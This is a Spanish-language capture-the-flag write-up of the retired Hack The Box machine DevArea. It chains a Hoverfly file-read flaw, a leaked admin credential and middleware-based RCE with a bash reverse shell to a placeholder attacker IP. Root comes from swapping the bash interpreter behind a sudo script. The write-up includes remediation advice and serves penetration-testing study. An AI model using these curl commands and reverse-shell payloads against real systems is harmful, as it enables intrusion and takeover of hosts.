# DevArea — Hack The Box

Máquina Linux retirada. El interés de esta caja no está en una CVE concreta sino en una idea más general: **una API de administración que permite definir "qué binario se ejecuta sobre cada petición" es un RCE por diseño**, y basta con encontrar la forma de autenticarse contra ella.

**Cadena:** LFI en Hoverfly → credencial de administración filtrada → RCE configurando el middleware del proxy → shell de usuario → escalada sustituyendo el intérprete que invoca un script con `sudo`.

---

## 1. Reconocimiento

```bash
nmap -sS -sCV -Pn -A -p- --open --min-rate 5000 -oN scan.nmap 10.129.13.205
```

```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    2 ftp      ftp          4096 Sep 22  2025 pub
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu
80/tcp   open  http    Apache httpd 2.4.58
|_http-title: Did not follow redirect to http://devarea.htb/
8080/tcp open  http    Jetty 9.4.27.v20200227
8500/tcp open  http    Golang net/http server
|   This is a proxy server. Does not respond to non-proxy requests.
8888/tcp open  http    Golang net/http server
|_http-title: Hoverfly Dashboard
```

Seis puertos, y la lectura importante está en los dos últimos:

| Puerto | Qué es | Por qué importa |
|---|---|---|
| 21 | FTP anónimo | Superficie a revisar, pero aquí no fue la vía |
| 80 | Redirige a `devarea.htb` | Hay virtual hosting → `/etc/hosts` |
| 8500 | Se autodescribe como **proxy** | Es el plano de datos de Hoverfly |
| 8888 | **Hoverfly Dashboard** | Es el plano de **administración** |

Que un mismo servicio exponga a la vez su plano de datos y su plano de administración es la señal que orienta todo lo demás. Si consigo hablar con el 8888, probablemente pueda cambiar cómo se comporta el 8500.

```bash
echo '10.129.13.205 devarea.htb' | sudo tee -a /etc/hosts
```

## 2. Qué es Hoverfly y dónde está el problema

[Hoverfly](https://github.com/SpectoLabs/hoverfly) es un proxy de **virtualización de APIs**: se coloca entre un cliente y un servicio real para grabar, simular o modificar tráfico. Se usa en entornos de test, que es exactamente el tipo de herramienta que acaba expuesta sin querer.

Tiene una funcionalidad de **middleware**: puedes indicarle un binario y un script, y Hoverfly los ejecuta sobre cada petición y respuesta que atraviesa el proxy. Es su forma legítima de permitir transformaciones de tráfico personalizadas.

Ahí está el problema conceptual: *"ejecuta este binario con estos argumentos sobre cada request"* es la definición de ejecución remota de comandos. La función no es un fallo — el fallo es que la API que la configura sea alcanzable.

### El vector de acceso: LFI en la importación de esquemas

La versión desplegada es vulnerable a una lectura arbitraria de archivos a través de la importación de esquemas XOP/MTOM.

> [!NOTE] Advisory oficial
> [GHSA-r4h8-hfp2-ggmf](https://github.com/SpectoLabs/hoverfly/security/advisories/GHSA-r4h8-hfp2-ggmf)

El parser de esquemas resuelve referencias externas sin restringir la ruta, así que se puede apuntar a un archivo local del servidor y recuperar su contenido en la respuesta. Leyendo el archivo de configuración del propio servicio aparece la credencial de administración del dashboard.

Esto es una **XXE / external entity resolution** aplicada a MTOM: el mismo patrón de siempre, un parser que confía en referencias que vienen del atacante.

## 3. De LFI a ejecución de comandos

Con la credencial se pide un token a la API de administración:

```bash
curl -s -X POST http://devarea.htb:8888/api/token-auth \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"<credencial-filtrada>"}'
```

Devuelve un JWT. Con él ya se puede escribir en el endpoint de middleware:

```bash
curl -s -X PUT http://devarea.htb:8888/api/v2/hoverfly/middleware \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{
    "binary": "/bin/bash",
    "script": "#!/bin/bash\nbash -i >& /dev/tcp/<IP_ATACANTE>/4444 0>&1"
  }'
```

`binary` es qué se ejecuta y `script` es lo que recibe. Poniendo `/bin/bash` como binario, el "script de transformación de tráfico" pasa a ser simplemente un comando.

### El detalle que hace que funcione

Configurar el middleware **no lo ejecuta**. Hoverfly solo lo invoca cuando hay tráfico atravesando el proxy, y el proxy es el puerto `8500`, no el `8888`.

Hay que provocar ese tráfico enviando una petición *a través* del proxy:

```bash
curl -s --proxy http://admin:<credencial>@devarea.htb:8500 http://devarea.htb/
```

Ahí Hoverfly procesa la petición, ejecuta el middleware sobre ella y dispara la reverse shell.

> [!TIP] La idea transferible
> El plano de administración y el plano de datos estaban separados en puertos distintos, y **la explotación necesita los dos**: uno para configurar la carga, otro para activarla. Cuando una herramienta expone "configura" y "ejecuta" en superficies separadas, hay que buscar las dos — configurar sin disparar deja la impresión de que el ataque no funcionó.

## 4. Escalada a root

Con shell de usuario, la enumeración de `sudo` revela un script ejecutable con privilegios:

```bash
sudo -l
```

```
(root) NOPASSWD: /opt/syswatch/syswatch.sh
```

El script en sí no acepta entrada manipulable, así que no hay inyección de argumentos evidente. Lo que sí tiene es un shebang `#!/bin/bash`.

### La técnica: sustituir el intérprete, no el script

El script no es escribible, pero **el intérprete que lo ejecuta sí puede serlo** según los permisos del sistema. Si se puede reemplazar `/usr/bin/bash` antes de que `sudo` invoque el script, el kernel cargará el binario sustituido para ejecutarlo — y lo hará ya con privilegios de root, porque `sudo` eleva antes de que el shebang se resuelva.

La secuencia:

1. Preparar un `bash` modificado que, al arrancar, abra una segunda reverse shell.
2. Liberar el binario en uso para poder reemplazarlo.
3. Copiarlo sobre `/usr/bin/bash`.
4. Invocar `sudo /opt/syswatch/syswatch.sh`.

El shebang resuelve a `/usr/bin/bash`, que ya no es el original, y la shell resultante corre como root.

> [!WARNING] Causa raíz para el informe
> Es una variante de **CWE-367 (TOCTOU)** combinada con abuso de binarios de confianza. El hallazgo **no** es "un script tenía `sudo`" — eso es una decisión de diseño legítima. El hallazgo es que la ruta de confianza entre `sudo` y el intérprete no está protegida: el usuario que puede invocar el script también puede alterar lo que ese script termina ejecutando.
>
> **Remediación:** `Defaults secure_path` en `sudoers`, permisos restrictivos sobre el intérprete y las rutas que resuelve, y validación de integridad de los binarios invocados desde scripts privilegiados. Restringir el `sudo` sin corregir la ruta de confianza no cierra el problema.

## 5. Qué me llevo de esta máquina

- **Las herramientas de testing son superficie de ataque.** Hoverfly, mocks de API, proxies de desarrollo: existen para manipular tráfico, así que un acceso administrativo a ellas es casi siempre ejecución de código.
- **"Configurar" y "disparar" pueden estar en sitios distintos.** Perdí tiempo pensando que el middleware no funcionaba cuando lo que faltaba era generar tráfico por el proxy.
- **En privesc, mira lo que hay debajo del objetivo.** El script no era modificable; el intérprete sí. La cadena de confianza es más larga que el archivo que estás mirando.

---

*Máquina retirada. No se incluyen flags.*
